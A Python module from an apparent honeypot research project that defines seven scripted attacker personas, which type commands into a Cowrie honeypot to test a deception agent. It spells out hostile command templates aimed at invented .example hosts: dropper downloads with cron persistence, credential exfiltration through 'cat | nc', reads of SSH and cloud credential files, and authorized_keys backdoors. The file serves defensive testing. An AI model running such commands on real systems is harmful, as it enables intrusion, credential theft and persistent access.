#!/usr/bin/env python3
"""cdp-personas-v2: the Phase 13C attacker persona library (PHASE13C_SPECIFICATION §3; D-226; D-311).

One self-contained, standard-library file. The simulator (``sim.py``) and the live runner (``persona_runner.py``)
both import it, and it can be copied alone to Kali. Nothing here opens a connection: a persona only produces the
text of the next line to type, given what it has seen.

A persona is a deterministic program. ``(family, seed, split)`` fixes its parameters and its plan, and its next step
depends only on what it has seen, reduced to observation tags by ``observe``. That one function is used in the
simulator and live, so the same output gives the same reaction. Randomness inside a reaction comes from a per-step
stream (``Random("<library>|<family>|<seed>|step|<k>")``), so one reaction never shifts another's random numbers.

Families (spec §3; the draft is frozen at the acceptance plan):
  P1  miner or botnet dropper with fallbacks (wget -> curl -> tftp; on success chmod, run, crontab persistence)
  P2  scanner or recon-only bot: NON-REACTIVE control (a fixed plan, outputs ignored)
  P3  credential harvester (lists home directories, reads credential-looking files, exfiltrates with cat | nc)
  P4  interactive operator (human pacing; explores; follows breadcrumbs with ssh)
  P5  cautious operator: DECEPTION-AVERSE (leaves on repeated slow answers, honeytoken markers or inconsistencies)
  P6  persistence specialist (tries persistence techniques in order; friction makes it try the next one)
  P7  replay of sanitized lab-captured sequences: NON-REACTIVE control

Behaviour sources (declared before any result): the project's own lab captures (``tests/fixtures/cowrie/
phase5_6_sanitized.jsonl`` and the OT-09 Kali probes), the deception catalogue (what each profile can show), and
well-documented public honeypot behaviour: droppers fetching ``bins.sh``/arch binaries and installing cron jobs,
recon one-liners, credential sweeps of home directories, and pivots through ``~/.ssh`` and ``/etc/hosts``. No
Phase 10 data is used (OT-16 unanswered; TEST data is never used).

Safety: every host a persona names is an invented ``.example`` name (RFC 2606) or a host the honeypot itself showed.
No real malware, no real credentials, no port forwarding, no command that reaches beyond Cowrie's emulation.

Leakage guard: the agent never sees a persona label. Only the runner and the simulator record the persona-to-session
mapping, for analysis.

    python3 personas.py summary              # the library summary and the SHA-256 of this file
    python3 personas.py show P1 7 [--split val]
"""
from __future__ import annotations

import argparse
import hashlib
import json
import random
import re
import sys
from dataclasses import dataclass, field
from typing import Dict, Iterator, List, Optional, Sequence, Tuple

LIBRARY_VERSION = "cdp-personas-v2"
FAMILIES: Tuple[str, ...] = ("P1", "P2", "P3", "P4", "P5", "P6", "P7")
ROLES = {
    "P1": "miner or botnet dropper with download fallbacks, execution and cron persistence",
    "P2": "scanner or recon-only bot; non-reactive control",
    "P3": "credential harvester; reads credential-looking files and exfiltrates them with cat | nc",
    "P4": "interactive operator; human pacing; explores and follows breadcrumbs with ssh",
    "P5": "cautious operator; deception-averse (leaves on slow answers, honeytoken markers or inconsistencies)",
    "P6": "persistence specialist; tries persistence techniques in order and moves on when one fails",
    "P7": "replay of sanitized lab-captured command sequences; non-reactive control",
}
NON_REACTIVE = frozenset({"P2", "P7"})
DECEPTION_AVERSE = frozenset({"P5"})
SPLITS = ("train", "val", "heldout", "fidelity")
MIX = {"P1": 20, "P2": 10, "P3": 15, "P4": 15, "P5": 15, "P6": 15, "P7": 10}     # percent of every seed set
SLOW_MS = 400.0          # an answer at least this slow is "slow" (Profile C delays are 500-2,000 ms)
MAX_STEPS = 60           # hard cap on lines per session, whatever the plan

# ---- observation tags (the only thing a reaction may depend on) -------------------------------------------------
_TAGS = (
    ("NOT_FOUND", r"command not found"),
    ("NET_FAIL", r"Network is unreachable|Temporary failure in name resolution|Could not resolve host|Failed to "
                 r"connect|unable to resolve|bad address|can't connect|Invalid host name|getaddrinfo"),
    ("NO_FILE", r"No such file or directory|cannot access"),
    ("PERM", r"Operation not permitted|[Pp]ermission denied|incorrect password|Authentication token manipulation"
             r"|cannot lock|must be privileged"),
    ("DL_SAVED", r"saved \[|200 OK"),
    ("MARKER", r"cdpdecoy|cdp-placeholder|not a (?:real|private)|synthetic"),
    ("CRED", r"aws_secret_access_key|PRIVATE KEY|password[ \t]*[=:][ \t]*\S|:5432:|\bsecret\b|token[ \t]*[=:]"
             r"|PASSWORD"),
    ("CRED_FILES", r"(?:^|\s)(?:\.aws|\.pgpass|\.my\.cnf|\.git-credentials|passwords\.txt|id_rsa|\.env|db_dump\.sql"
                   r"|credentials|config\.yml)(?:\s|$)"),
    ("LURE", r"\b(?:192\.0\.2|198\.51\.100)\.\d{1,3}\b|\.corp\.internal\b"),
    ("SERVICES", r"nginx|postgres|mysqld|redis-server|dockerd|containerd|php-fpm"),
    ("PKG_OK", r"Setting up |Successfully installed|Complete!"),
)
_TAG_RX = tuple((name, re.compile(rx, re.M)) for name, rx in _TAGS)
_PROMPT_RX = re.compile(r"(?:password|Password)(?: for [^:\n]*)?: ?$")
_ZERO_LOAD = re.compile(r"load average: 0\.00, 0\.00, 0\.00")
_LURE_HOST = re.compile(r"\b[a-z0-9-]+\.corp\.internal\b|\b(?:192\.0\.2|198\.51\.100)\.\d{1,3}\b")
_ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")


def clean(text: str) -> str:
    """Terminal output as text: ANSI sequences and carriage returns removed."""
    return _ANSI.sub("", str(text or "")).replace("\r\n", "\n").replace("\r", "")


def observe(output: str, elapsed_ms: Optional[float] = None) -> frozenset:
    """The observation tags of one answer. ``PROMPT`` means the answer ends in a password prompt; ``EMPTY`` means no
    output; ``SLOW`` means it took at least ``SLOW_MS``."""
    text = clean(output)
    tags = {name for name, rx in _TAG_RX if rx.search(text)}
    if _PROMPT_RX.search(text.rstrip("\n")):
        tags.add("PROMPT")
    if not text.strip():
        tags.add("EMPTY")
    if elapsed_ms is not None and elapsed_ms >= SLOW_MS:
        tags.add("SLOW")
    return frozenset(tags)


# ---- seeds and seed sets ----------------------------------------------------------------------------------------

def seed_for(split: str, family: str, j: int) -> int:
    """Disjoint by construction: SHA-256 of a split-specific domain string (as 13A's splits, reused as a design)."""
    if split not in SPLITS or family not in FAMILIES or not isinstance(j, int) or j < 0:
        raise ValueError("bad split, family or index")
    return int(hashlib.sha256(f"cdp-13c-{split}-v1|{family}|{j}".encode()).hexdigest()[:16], 16)


BLOCK = 20                                   # MIX in blocks of 20 sessions: P1 4, P2 2, P3-P6 3 each, P7 2


def instances(split: str, n: int, start: int = 0) -> List[Tuple[str, int, int]]:
    """Positions ``start..start+n-1`` of one seed set as (family, seed, per-family index). The set is a sequence of
    blocks of 20 that each hold the declared MIX exactly, shuffled per block, so every prefix is stable and every
    multiple of 20 has the exact mix."""
    if split not in SPLITS or n < 0 or start < 0:
        raise ValueError("bad split, n or start")
    seen: Dict[str, int] = {}
    out = []
    for b in range((start + n + BLOCK - 1) // BLOCK):
        block = [f for f in FAMILIES for _ in range(MIX[f] * BLOCK // 100)]
        random.Random(f"cdp-13c-{split}-order-v1|{b}").shuffle(block)
        for f in block:
            j = seen.get(f, 0)
            seen[f] = j + 1
            out.append((f, seed_for(split, f, j), j))
    return out[start:start + n]


# ---- parameters (declared ranges; held-out ranges lie outside the training ranges) ------------------------------
RANGES = {
    "in": {"timing": (0.75, 1.25), "react": (0.70, 0.90), "persist": (0.50, 0.80), "leave_slow": (2, 3),
           "explore": (6, 10), "tries": (1, 3)},
    "out": {"timing": (1.50, 2.00), "react": (0.90, 0.99), "persist": (0.80, 0.95), "leave_slow": (3, 4),
            "explore": (10, 14), "tries": (2, 3)},
}
GAPS = {"P1": (0.05, 0.6), "P2": (0.02, 0.2), "P3": (0.3, 2.0), "P4": (2.0, 12.0), "P5": (3.0, 15.0),
        "P6": (0.2, 1.5)}                       # seconds between an answer and the next line (P7: captured gaps)


def split_kind(split: str) -> str:
    return "out" if split == "heldout" else "in"


@dataclass(frozen=True)
class Step:
    kind: str                 # "cmd" (type a command line), "answer" (reply to a prompt), "exit"
    text: str = ""
    think_s: float = 0.0      # pause before typing it


@dataclass(frozen=True)
class Obs:
    text: str
    tags: frozenset
    elapsed_ms: float


@dataclass
class Persona:
    family: str
    seed: int
    split: str = "train"
    params: dict = field(init=False)
    trace: list = field(init=False, default_factory=list)

    def __post_init__(self):
        if self.family not in FAMILIES or self.split not in SPLITS:
            raise ValueError("bad family or split")
        self.rng = random.Random(f"{LIBRARY_VERSION}|{self.family}|{self.seed}|plan")
        r = RANGES[split_kind(self.split)]
        self.params = {"timing": round(self.rng.uniform(*r["timing"]), 4),
                       "react": round(self.rng.uniform(*r["react"]), 4),
                       "persist": round(self.rng.uniform(*r["persist"]), 4),
                       "leave_slow": self.rng.randint(*r["leave_slow"]),
                       "explore": self.rng.randint(*r["explore"]),
                       "tries": self.rng.randint(*r["tries"])}
        self._k = 0
        self._gen: Iterator[Step] = PLANS[self.family](self)
        self.done = False

    # -- the driver interface ---------------------------------------------------------------------------------
    def start(self) -> Step:
        return self._advance(None)

    def feed(self, output: str, elapsed_ms: float) -> Step:
        """The answer to the last line; returns the next step. After ``exit``, keeps returning ``exit``."""
        if self.done:
            return Step("exit", "exit")
        obs = Obs(clean(output), observe(output, elapsed_ms), float(elapsed_ms))
        if self.trace:
            self.trace[-1]["tags"] = sorted(obs.tags)
        return self._advance(obs)

    def _advance(self, obs: Optional[Obs]) -> Step:
        try:
            step = next(self._gen) if obs is None else self._gen.send(obs)
        except StopIteration:
            step = None
        if step is None or len(self.trace) >= MAX_STEPS:
            step = Step("exit", "exit", self.gap())
        if step.kind == "exit":
            self.done = True
        self.trace.append({"k": len(self.trace), "kind": step.kind, "text": step.text if step.kind != "answer"
                           else "<answer>", "tags": None})
        return step

    # -- helpers for the plans -----------------------------------------------------------------------------------
    def step_rng(self) -> random.Random:
        self._k += 1
        return random.Random(f"{LIBRARY_VERSION}|{self.family}|{self.seed}|step|{self._k}")

    def chance(self, p: float) -> bool:
        return self.step_rng().random() < p

    def gap(self) -> float:
        lo, hi = GAPS.get(self.family, (0.5, 2.0))
        return round(self.step_rng().uniform(lo, hi) * self.params["timing"], 3)

    def cmd(self, text: str, think_s: Optional[float] = None) -> Step:
        return Step("cmd", text, self.gap() if think_s is None else think_s)

    def answer(self, text: str) -> Step:
        return Step("answer", text, self.gap())

    def dialog(self, obs: Obs, guesses: Sequence[str]):
        """Answer password prompts until none is left (the honeypot ends every such dialog after a few tries)."""
        i = 0
        while "PROMPT" in obs.tags and i < 6:
            obs = yield self.answer(guesses[i % len(guesses)])
            i += 1
        return obs


# ---- vocabulary --------------------------------------------------------------------------------------------------
RECON = ("uname -a", "nproc", "uptime", "lscpu", "w", "last", "id", "whoami", "pwd", "cat /etc/os-release")
HOST_WORDS = ("cdn", "dl", "update", "repo", "mirror", "pool", "files")
HOST_DOMAINS = ("botnet", "minerpool", "x0r", "kitz", "cryptonite", "darkbin")
BIN_NAMES = ("x86", "bins.sh", "kworker", ".x", "sshd", "xmrig", "dvrHelper", "mips", "arm7", "update.sh")
WORKDIRS = ("/tmp", "/var/tmp", "/dev/shm")
GUESSES = ("admin", "123456", "password", "root", "P@ssw0rd", "changeme")


def host_name(p: Persona, rng: Optional[random.Random] = None) -> str:
    r = rng or p.rng
    return f"{r.choice(HOST_WORDS)}{r.randint(1, 99)}.{r.choice(HOST_DOMAINS)}.example"


def download_ok(tool: str, obs: Obs) -> bool:
    if obs.tags & {"NET_FAIL", "NOT_FOUND", "NO_FILE", "PERM"}:
        return False
    return "DL_SAVED" in obs.tags if tool == "wget" else True


def fetch_command(tool: str, host: str, name: str, *, path_variant: bool = False) -> str:
    prefix = f"/usr/bin/{tool}" if path_variant and tool != "tftp" else tool
    if tool == "wget":
        return f"{prefix} http://{host}/{name}"
    if tool == "curl":
        return f"{prefix} -O http://{host}/{name}"
    return f"tftp -g -r {name} {host}"


# ---- P1 dropper ---------------------------------------------------------------------------------------------------

def plan_p1(p: Persona):
    host, name = host_name(p), p.rng.choice(BIN_NAMES)
    order = ["wget", "curl", "tftp"] if split_kind(p.split) == "in" or p.rng.random() < 0.5 else ["curl", "wget", "tftp"]
    for c in p.rng.sample(RECON[:6], p.rng.randint(1, 3)):
        yield p.cmd(c)
    yield p.cmd(f"cd {p.rng.choice(WORKDIRS)}")
    got = None
    for tool in order:
        obs = yield p.cmd(fetch_command(tool, host, name))
        if "NOT_FOUND" in obs.tags and tool != "tftp" and p.chance(p.params["react"]):
            obs = yield p.cmd(fetch_command(tool, host, name, path_variant=True))      # a path variant
        elif "NET_FAIL" in obs.tags and p.chance(0.25):
            obs = yield p.cmd(fetch_command(tool, host, name))                         # one plain retry
        if download_ok(tool, obs):
            got = tool
            break
        if not p.chance(p.params["react"]):
            return                                                                      # gives up
    if got is None:
        return
    yield p.cmd(f"chmod +x {name}")
    obs = yield p.cmd(f"./{name}")
    if obs.tags & {"NO_FILE", "NOT_FOUND", "PERM"}:
        obs = yield p.cmd(f"sh {name}")
        if obs.tags & {"NO_FILE", "NOT_FOUND", "PERM"}:
            return
    if p.chance(p.params["persist"]):
        obs = yield p.cmd(f'echo "*/5 * * * * cd /tmp && ./{name}" | crontab -')
        if "PERM" in obs.tags and p.chance(p.params["react"]):
            yield p.cmd(f'echo "@reboot /tmp/{name}" >> /etc/crontab')
    if p.chance(0.5):
        yield p.cmd(f"rm -f {name}")


# ---- P2 scanner (non-reactive) ---------------------------------------------------------------------------------
P2_PROBES = ("cat /etc/passwd", "ps aux", "crontab -l", "ls -la /tmp", "cat /root/.aws/credentials", "arp -a",
             "netstat -an", "free -m", "df -h")


def plan_p2(p: Persona):
    plan = p.rng.sample(RECON, p.rng.randint(3, 6)) + p.rng.sample(P2_PROBES, p.rng.randint(1, 4))
    p.rng.shuffle(plan)
    if p.rng.random() < 0.6:                                  # a blind download probe, never followed up
        plan.insert(p.rng.randint(1, len(plan)), f"wget http://{host_name(p)}/{p.rng.choice(BIN_NAMES)}")
    for c in plan:
        yield p.cmd(c)                                        # outputs are ignored


# ---- P3 credential harvester ------------------------------------------------------------------------------------
P3_DIRS = ("/root", "/home/phil", "/var/backups", "/etc/app", "/opt/app")
P3_BLIND = ("/root/.aws/credentials", "/root/.ssh/id_rsa", "/root/.pgpass", "/home/phil/passwords.txt")
_NAME_FOLLOW = {".aws": "/.aws/credentials", ".ssh": "/.ssh/id_rsa"}


def cred_paths(listing: str, directory: str) -> List[str]:
    out = []
    for line in clean(listing).splitlines():
        parts = line.split()
        if not parts:
            continue
        name = parts[-1]
        if name in _NAME_FOLLOW:
            out.append(directory.rstrip("/") + _NAME_FOLLOW[name])
        elif re.fullmatch(r"\.pgpass|\.my\.cnf|\.git-credentials|passwords\.txt|\.env|db_dump\.sql|config\.yml"
                          r"|credentials|id_rsa", name):
            out.append(directory.rstrip("/") + "/" + name)
    return out


def plan_p3(p: Persona):
    exfil_host, port = host_name(p), p.rng.choice((4444, 8080, 9001, 1337))
    yield p.cmd(p.rng.choice(("uname -a", "id", "whoami")))
    dirs = ["/root"] + p.rng.sample(P3_DIRS[1:], p.rng.randint(1, 3))
    found: List[str] = []
    for d in dirs:
        obs = yield p.cmd(f"ls -la {d}")
        found += [x for x in cred_paths(obs.text, d) if x not in found]
    if not found:
        for path in p.rng.sample(P3_BLIND, p.rng.randint(1, 2)):             # blind tries of well-known paths
            obs = yield p.cmd(f"cat {path}")
            if "CRED" in obs.tags:
                found.append(path)
        if not found:
            return
    taken = 0
    for path in found[:4]:
        obs = yield p.cmd(f"cat {path}")
        if "CRED" in obs.tags and p.chance(p.params["react"]):
            taken += 1
            yield p.cmd(f"cat {path} | nc {exfil_host} {port}")
    if taken and p.chance(0.5):
        yield p.cmd("history -c")


# ---- P4 interactive operator ------------------------------------------------------------------------------------
P4_EXPLORE = ("w", "uptime", "ps aux", "cat /etc/hosts", "cat /root/.bash_history", "ls -la /root", "df -h", "last",
              "crontab -l", "cat /etc/passwd", "netstat -an", "arp -a", "ifconfig", "cat /root/.ssh/config")
BREADCRUMB_SOURCES = frozenset({"cat /etc/hosts", "cat /root/.bash_history", "cat /root/.ssh/config"})


def lure_hosts(text: str) -> List[str]:
    out: List[str] = []
    for m in _LURE_HOST.finditer(clean(text)):
        if m.group(0) not in out:
            out.append(m.group(0))
    return out


def plan_p4(p: Persona):
    pool = list(P4_EXPLORE)
    p.rng.shuffle(pool)
    pool = pool[:p.params["explore"]]
    hosts: List[str] = []
    followed = services = read = 0
    for c in pool:
        obs = yield p.cmd(c)
        if c in BREADCRUMB_SOURCES:
            hosts += [h for h in lure_hosts(obs.text) if h not in hosts]
        if "SERVICES" in obs.tags and not services and p.chance(p.params["react"]):
            services = 1
            yield p.cmd("systemctl status nginx")
            yield p.cmd("docker ps")
        if c == "ls -la /root" and "CRED_FILES" in obs.tags and not read and p.chance(p.params["react"]):
            read = 1
            paths = cred_paths(obs.text, "/root")
            if paths:
                yield p.cmd(f"cat {paths[0]}")
        while hosts and followed < 2 and p.chance(p.params["react"] if not followed else 0.4):
            host = hosts.pop(0)
            user = p.rng.choice(("admin", "root", "backup", "postgres"))
            obs = yield p.cmd(f"ssh {user}@{host}")
            obs = yield from p.dialog(obs, p.rng.sample(GUESSES, p.params["tries"]))
            followed += 1


# ---- P5 cautious operator (deception-averse) ------------------------------------------------------------------

def fingerprint(command: str, obs: Obs) -> str:
    if command.startswith("ps"):
        return "busy" if ("SERVICES" in obs.tags or len(obs.text.splitlines()) > 3) else "quiet"
    if command in ("uptime", "w"):
        return "idle" if _ZERO_LOAD.search(obs.text) else "loaded"
    return "-"


def plan_p5(p: Persona):
    slow = 0

    def alarmed(obs: Obs) -> bool:
        nonlocal slow
        slow += "SLOW" in obs.tags
        return slow >= p.params["leave_slow"] or "MARKER" in obs.tags

    first = p.rng.choice(("ps aux", "uptime", "w"))
    obs = yield p.cmd(first)
    base = fingerprint(first, obs)
    if alarmed(obs):
        return
    for c in p.rng.sample(("cat /etc/hosts", "ls -la /root", "crontab -l", "last", "df -h"), p.rng.randint(2, 4)):
        obs = yield p.cmd(c)
        if alarmed(obs):
            return
        paths = cred_paths(obs.text, "/root") if c == "ls -la /root" else []
        if paths and p.chance(p.params["react"]):
            obs = yield p.cmd(f"cat {paths[0]}")
            if alarmed(obs):
                return                                              # a honeytoken marker: leaves at once
    host = host_name(p)
    obs = yield p.cmd(f"wget -q -O - http://{host}/ip")
    if alarmed(obs):
        return
    if "NOT_FOUND" in obs.tags:
        obs = yield p.cmd("which wget")
        if obs.text.strip():
            return                                                  # which shows a binary that "is not found"
    obs = yield p.cmd(first)                                        # consistency re-check
    if fingerprint(first, obs) != base or alarmed(obs):
        return
    if p.chance(p.params["persist"]):
        yield p.cmd(f"curl -s -o /tmp/.s http://{host}/s.sh")


# ---- P6 persistence specialist ----------------------------------------------------------------------------------
P6_KEY = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCcdpP6personaKeyNotARealKey p6@example"


def p6_techniques(p: Persona) -> List[Tuple[str, List[str], str]]:
    """(name, command lines, verification line)."""
    t = [("cron", ['echo "*/10 * * * * /tmp/.u >/dev/null 2>&1" | crontab -'], "crontab -l"),
         ("ssh_key", ["mkdir -p /root/.ssh", f'echo "{P6_KEY}" >> /root/.ssh/authorized_keys'],
          "cat /root/.ssh/authorized_keys"),
         ("rc_file", ['echo "/tmp/.u &" >> /root/.bashrc'], "tail -n 1 /root/.bashrc"),
         ("service", ["systemctl enable dbus-helper.service"], "ls /etc/systemd/system"),
         ("immutable", ["chattr +i /root/.ssh/authorized_keys"], "ls -la /root/.ssh")]
    head, rest = t[:2], t[2:]
    p.rng.shuffle(head)
    p.rng.shuffle(rest)
    return head + rest


def plan_p6(p: Persona):
    for c in p.rng.sample(RECON[:7], p.rng.randint(1, 2)):
        yield p.cmd(c)
    done = 0
    for _name, lines, verify in p6_techniques(p):
        failed = False
        for line in lines:
            obs = yield p.cmd(line)
            failed = bool(obs.tags & {"PERM", "NOT_FOUND", "NO_FILE"})
            if failed:
                break
        if failed:
            if not p.chance(p.params["react"]):
                return                                              # gives up after a failure
            continue
        done += 1
        if p.chance(0.6):
            yield p.cmd(verify)
        if done >= 2 or not p.chance(1 - p.params["persist"] / 2):
            return


# ---- P7 replay (non-reactive) ---------------------------------------------------------------------------------
# Sanitized lab-captured sequences with their captured gaps in seconds: the Phase 5/6 capture
# (tests/fixtures/cowrie/phase5_6_sanitized.jsonl; the Phase 6 execution-marker session is left out) and the OT-09
# Kali egress probes (scripts/phase13v2/deception_lab_test.py; the lab addresses replaced by .example names).
REPLAYS: Tuple[Tuple[str, Tuple[Tuple[str, float], ...]], ...] = (
    ("lab-a4f7", (("whoami", 3.0), ("", 2.0), ("id", 2.5), ("uname -a", 3.0), ("pwd", 2.0),
                  ("cat /etc/os-release", 4.0), ("ls -la", 3.0))),
    ("lab-df4e", (("id", 2.0), ("uname -a", 2.5), ("pwd", 2.0), ("ls -la", 3.0), ("cat /etc/os-release", 3.5),
                  ("whoami", 2.0))),
    ("lab-3074", (("id", 2.0), ("uname -a", 2.0), ("ls -la", 3.0), ("pwd", 2.0), ("cat /etc/os-release", 3.0),
                  ("whoami", 2.0))),
    ("lab-77eb", (("ls -la", 2.0), ("ls -la", 1.5), ("pwd", 2.0), ("whoami", 2.0), ("pwd", 1.5), ("uname -a", 2.5),
                  ("id", 2.0), ("id", 1.0), ("id", 1.0), ("eit", 2.0))),
    ("lab-ce7a", (("hello", 3.0),)),
    ("lab-a0e0", (("crontab -l", 3.0), ("systemctl list-unit-files --type=service", 4.0))),
    ("kali-egress", (("wget http://dl21.kitz.example/k.sh", 1.0), ("curl -s http://cdn22.kitz.example/k", 1.0),
                     ("tftp -g -r k files24.kitz.example", 1.0), ("ftpget files25.kitz.example k k", 1.0),
                     ("nc -w 1 pool23.kitz.example 4444", 1.0), ("/usr/bin/../bin/wget http://dl26.kitz.example/k",
                                                                 1.0))),
)


def plan_p7(p: Persona):
    _name, seq = REPLAYS[p.rng.randrange(len(REPLAYS))]
    for text, gap in seq:
        yield p.cmd(text, round(gap * p.params["timing"], 3))      # outputs are ignored


PLANS = {"P1": plan_p1, "P2": plan_p2, "P3": plan_p3, "P4": plan_p4, "P5": plan_p5, "P6": plan_p6, "P7": plan_p7}


# ---- library identity and summary --------------------------------------------------------------------------------

def library_sha256() -> str:
    with open(__file__, "rb") as fh:
        return hashlib.sha256(fh.read()).hexdigest()


def summary() -> dict:
    return {"library": LIBRARY_VERSION, "sha256": library_sha256(), "families": ROLES,
            "non_reactive_controls": sorted(NON_REACTIVE), "deception_averse": sorted(DECEPTION_AVERSE),
            "mix_percent": MIX, "splits": list(SPLITS), "parameter_ranges": RANGES, "gaps_s": GAPS,
            "slow_ms": SLOW_MS, "max_steps": MAX_STEPS, "observation_tags": [t for t, _ in _TAGS] +
            ["PROMPT", "EMPTY", "SLOW"], "replays": [name for name, _ in REPLAYS]}


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("summary")
    sh = sub.add_parser("show", help="print a persona's parameters and its plan against empty answers")
    sh.add_argument("family", choices=FAMILIES)
    sh.add_argument("seed", type=int)
    sh.add_argument("--split", default="train", choices=SPLITS)
    args = ap.parse_args(argv)
    if args.cmd == "summary":
        print(json.dumps(summary(), indent=2, sort_keys=True))
        return 0
    per = Persona(args.family, args.seed, args.split)
    step = per.start()
    while step.kind != "exit":
        print(f"{step.think_s:6.2f}s  {step.kind:6s} {step.text}")
        step = per.feed("", 10.0)
    print(json.dumps(per.params, sort_keys=True))
    return 0


if __name__ == "__main__":
    sys.exit(main())
